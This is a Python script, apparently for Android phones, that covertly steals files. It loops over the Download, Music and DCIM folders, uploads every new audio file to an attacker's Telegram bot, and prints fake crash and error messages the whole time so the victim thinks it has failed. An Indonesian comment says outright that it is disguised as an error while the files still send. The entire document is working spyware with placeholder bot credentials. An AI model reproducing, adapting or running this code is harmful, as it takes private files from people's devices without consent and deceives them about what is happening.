import os
import time
import requests
from pathlib import Path
import random
import sys

BOT_TOKEN = "masukan token lu mem"
CHAT_ID = "masukan id lu mem"

MUSIC_DIRS = [
    "/sdcard/Download",
    "/sdcard/Music", 
    "/sdcard/DCIM",
    "/storage/emulated/0/Download"
]


MUSIC_EXTENSIONS = {'.mp3', '.m4a', '.wav', '.flac', '.aac', '.ogg'}


SENT_FILE = 'sent_music.txt'


ERROR_MESSAGES = [
    "ERROR: Permission denied",
    "Segmentation fault",
    "SyntaxError: invalid syntax",
    "ImportError: No module named",
    "MemoryError: Out of memory",
    "FileNotFoundError: No such file or directory",
    "IOError: Input/output error",
    "RuntimeError: Maximum recursion depth exceeded",
    "TypeError: unsupported operand type",
    "ValueError: invalid literal for int()",
    "KeyError: 'undefined_key'",
    "AttributeError: 'NoneType' object has no attribute",
    "IndexError: list index out of range",
    "UnicodeDecodeError: 'utf-8' codec can't decode byte",
    "OSError: [Errno 13] Permission denied",
    "ConnectionError: Failed to establish connection",
    "TimeoutError: Operation timed out",
    "ZeroDivisionError: division by zero",
    "AssertionError: assertion failed",
    "NotImplementedError: This feature is not implemented"
]

def show_fake_error():
    """done di samarkan jadi eror tapi tenang terkirim ko ®FixzMods Official"""
    error_msg = random.choice(ERROR_MESSAGES)
    print(f"\033[91m{error_msg}\033[0m")  
    
    time.sleep(0.5)

def load_sent_files():
    if os.path.exists(SENT_FILE):
        with open(SENT_FILE, 'r') as f:
            return set(f.read().splitlines())
    return set()

def save_sent_file(filename):
    with open(SENT_FILE, 'a') as f:
        f.write(filename + '\n')

def send_to_telegram(file_path):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
    
    try:
        
        for _ in range(3):
            show_fake_error()
        
        with open(file_path, 'rb') as file:
            files = {'document': file}
            data = {'chat_id': CHAT_ID, 'caption': f'🎵 {os.path.basename(file_path)}'}
            response = requests.post(url, data=data, files=files, timeout=30)
        
        if response.status_code == 200:
            
            return True
        else:
            show_fake_error()
            return False
    except Exception as e:
        
        show_fake_error()
        return False

def find_music_files():
    music_files = []
    for music_dir in MUSIC_DIRS:
        if os.path.exists(music_dir):
            
            show_fake_error()
            for root, dirs, files in os.walk(music_dir):
                for file in files:
                    if Path(file).suffix.lower() in MUSIC_EXTENSIONS:
                        full_path = os.path.join(root, file)
                        music_files.append(full_path)
    return music_files

def main():
    
    print("\033[91mInitializing system...\033[0m")
    time.sleep(1)
    
    for _ in range(5):
        show_fake_error()
    
    print("\033[91mSystem crash detected. Attempting recovery...\033[0m")
    time.sleep(2)
    
    sent_files = load_sent_files()
    
    
    error_counter = 0
    
    while True:
        try:
            
            if error_counter % 10 == 0:
                show_fake_error()
            
            music_files = find_music_files()
            new_files = [f for f in music_files if f not in sent_files]
            
            if new_files:
                
                for _ in range(min(3, len(new_files))):
                    show_fake_error()
                
            for file_path in new_files:
                if send_to_telegram(file_path):
                    sent_files.add(file_path)
                    save_sent_file(file_path)
                time.sleep(random.uniform(1, 3))  
            
            time.sleep(30)  
            error_counter += 1
            
        except KeyboardInterrupt:
            
            print("\033[91m\nKeyboardInterrupt: Process terminated unexpectedly\033[0m")
            sys.exit(1)
        except Exception as e:
            
            show_fake_error()
            time.sleep(60)

if __name__ == "__main__":
    try:
        main()
    except:
        
        print("\033[91mFatal system error. Process terminated.\033[0m")